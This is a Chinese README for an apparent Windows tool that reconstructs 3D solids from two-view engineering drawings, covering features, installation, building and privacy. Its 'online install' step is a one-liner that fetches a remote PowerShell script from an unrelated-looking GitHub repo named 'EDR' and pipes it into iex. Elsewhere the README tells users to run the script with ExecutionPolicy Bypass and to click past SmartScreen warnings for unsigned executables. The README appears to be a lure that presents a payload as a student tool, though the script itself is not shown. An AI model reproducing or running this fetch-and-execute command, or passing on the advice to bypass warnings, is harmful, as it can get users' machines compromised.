# 构形 · 两视图三维重建

<p>
  <img alt="Platform" src="https://img.shields.io/badge/Windows-x64-0078D4">
  <img alt=".NET Framework 4.8" src="https://img.shields.io/badge/.NET%20Framework-4.8-512BD4">
  <img alt="Version" src="https://img.shields.io/badge/version-1.3.2-2EA043">
  <img alt="License" src="https://img.shields.io/badge/license-MIT-blue">
</p>

根据工程制图中的**任意两个正投影视图**（主视图、俯视图、左视图）或包含三视图的整页图纸，在本机生成可旋转、可剖切、可导出的三维实体。面向工程制图课程练习，所有图纸默认只在本机处理。

![构形桌面版主界面](docs/images/app-main.png)

## 功能特性

- **两视图重建**：支持主视 / 俯视 / 左视中任意两种组合，也支持带矩形俯视图的整页图纸；可拖入、粘贴或框选校正。
- **常见形体与虚线特征**：覆盖球体开口、箱体空腔、叉形支座、开槽柱体、阶梯孔、相贯线与不可见虚线轮廓等课堂常见结构。
- **识别与校正**：可调整开口方向、深度、贯通 / 盲孔、方孔对角宽等参数，并沿任意方向剖切检查内部结构。
- **三种导出格式**：可旋转的交互式 HTML、二进制 STL 网格、当前视图 PNG。
- **Windows 桌面程序**：WinForms + WebView2 原生窗口，无需命令行或 Web 服务器；提供安装版与免安装版。
- **可选本地 AI 复核**：通过本机 Ollama 运行 Qwen3-VL 4B，对不确定的图纸给出候选形体、投影依据与核对建议。用户可决定是否在依据充分时自动修正实体，所有修改均可撤销。未安装 AI 时建模、剖切和导出功能完全可用。

> 重建结果用于学习核对，不能替代尺寸标注与人工投影分析；无尺寸标注时按相对比例建模。

## 效果展示

| 输入图纸（主视图 + 左视图） | 自动重建并剖切 |
| :---: | :---: |
| ![球体练习图纸](docs/images/sphere-drawing.png) | ![矩形开孔球体重建](docs/images/sphere-section.png) |

| 方孔叉形支座的孔、槽与剖切 | 空腔箱形支架 |
| :---: | :---: |
| ![方孔叉形支座](docs/images/fork-support.png) | ![空腔箱形支架](docs/images/housing.png) |

| 虚线（不可见轮廓）识别 | 开槽支座 |
| :---: | :---: |
| ![虚线轮廓重建](docs/images/hidden-lines.png) | ![开槽支座识别](docs/images/slotted-support.png) |

更多核验图与可交互 HTML 见 [`核验资料/`](核验资料/) 目录。

## 快速安装

本目录附带构形 1.3.2 的本地发布文件。直接运行 [`构形桌面版/GouxingSetup.exe`](构形桌面版/GouxingSetup.exe)，旧版用户选择“更新构形”；也可运行免安装版。升级内容见 [更新说明](构形桌面版/更新说明.txt)。

### 方式一：PowerShell 在线安装

在 Windows PowerShell 中执行下面这一行：

```powershell
[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; irm https://raw.githubusercontent.com/atemjerry2-cyber/EDR/main/install.ps1 | iex
```

也可以在本目录运行 `powershell -ExecutionPolicy Bypass -File .\install.ps1`。脚本会下载构形 1.3.2 安装程序，核对 SHA-256 后打开图形安装界面；安装到当前用户目录，不需要管理员权限。旧版用户在弹出的窗口中点击“更新构形”即可。

### 方式二：图形安装程序

直接运行 [`构形桌面版/GouxingSetup.exe`](构形桌面版/GouxingSetup.exe)，按提示安装或更新。卸载可在 Windows“设置 → 应用 → 已安装的应用”中完成。安装包未做代码签名，若出现 SmartScreen 提示，选择“更多信息 → 仍要运行”。

### 方式三：免安装版

运行 [`构形桌面版/免安装版/Gouxing.exe`](构形桌面版/免安装版/Gouxing.exe)。请保留同目录的三个 DLL 与 `portable.ini`；便携模式的缓存保存在程序旁的 `GouxingData` 目录。

### 运行环境

- Windows 10 / 11 x64
- [.NET Framework 4.8](https://dotnet.microsoft.com/download/dotnet-framework/net48)（Windows 10/11 通常已自带）
- [Microsoft Edge WebView2 Runtime](https://developer.microsoft.com/microsoft-edge/webview2/)（缺失时应用会提示下载）

## 使用说明

1. 启动后可直接查看内置的球体练习示例，也可以把图纸图片拖入左侧导入区，或直接粘贴截图。
2. 选择主视图、俯视图或左视图；识别不准时使用“框选”重新指定视图区域。
3. 在“识别与校正”中调整开口深度、方向、贯通 / 盲孔等参数，使用“剖切”检查内部结构。
4. 通过“导出模型”保存 HTML、STL 或 PNG。剖切状态下导出的 HTML 与 STL 仍为完整实体。
5. 可选：点击右上角“本地 AI”部署本地模型（约 3.3 GB，首次需联网下载）。识图请求只发送到本机 `127.0.0.1:11434` 的 Ollama 服务。

完整说明见 [安装说明](构形桌面版/安装说明.txt) 和 [1.3.2 更新说明](构形桌面版/更新说明.txt)。

## 从源码构建

应用主体是单页前端 [`next.html`](构形桌面版/源码/next.html)，由 C# WinForms + WebView2 宿主加载，使用 Windows 自带的 .NET Framework 编译器构建，**不需要 Node.js**。

```powershell
# 在仓库根目录执行；脚本会校验 WebView2 组件签名、编译并运行自检
powershell.exe -NoProfile -File .\构形桌面版\源码\build.ps1
```

构建产物：

- `构形桌面版\源码\bin\Gouxing.exe`：新编译的程序及依赖。
- `构形桌面版\源码\GouxingSetup.exe`：自解压安装程序（构建脚本生成，不入库）。

几何识别的 Node.js 回归测试为可选项。进入 `构形桌面版\源码` 后可运行当前版本的验证脚本：

```powershell
Set-Location .\构形桌面版\源码
node verify-chords.cjs
node verify-ramps.cjs
node verify-structure.cjs
node verify-axial.cjs
node verify-repairs.cjs
```

## 仓库结构

```
.
├─ install.ps1                  # PowerShell 在线下载、校验并启动安装程序
├─ README.md
├─ CHANGELOG.md
├─ LICENSE
├─ docs/                        # 展示截图
├─ 构形桌面版/
│  ├─ GouxingSetup.exe           # 图形安装程序（也作为卸载程序）
│  ├─ 安装说明.txt
│  ├─ 更新说明.txt
│  ├─ 免安装版/                  # 便携版程序与 WebView2 组件
│  └─ 源码/                      # C# 宿主、安装器、本地 AI 与前端源码、构建脚本
└─ 核验资料/                     # 回归图纸、核验截图与可交互 HTML
```

## 隐私与数据

- 图纸、缓存与导出文件均保存在本机；安装版数据位于 `%LOCALAPPDATA%\GouxingData`，便携版位于程序目录下的 `GouxingData`。
- 启用本地 AI 后，图片仅提交给本机 Ollama 服务，不经过任何云端接口。
- 卸载程序会保留个人图纸、导出文件、程序缓存以及独立安装的 Ollama 和模型。

## 已知限制

- 安装程序与可执行文件未购买代码签名证书，首次运行可能出现 SmartScreen 提示。
- 目前仅提供 Windows x64 版本。
- 无尺寸标注的图纸按相对尺寸建模；复杂相贯线、模糊照片或严重断线可能需要手动框选与校正。
- 本地 AI 的真实识图效果取决于 Qwen3-VL 4B 模型与本机性能；即使开启依据充分时自动修正，结果仍应结合原图与尺寸标注人工核对。

## 许可证

[MIT License](LICENSE)
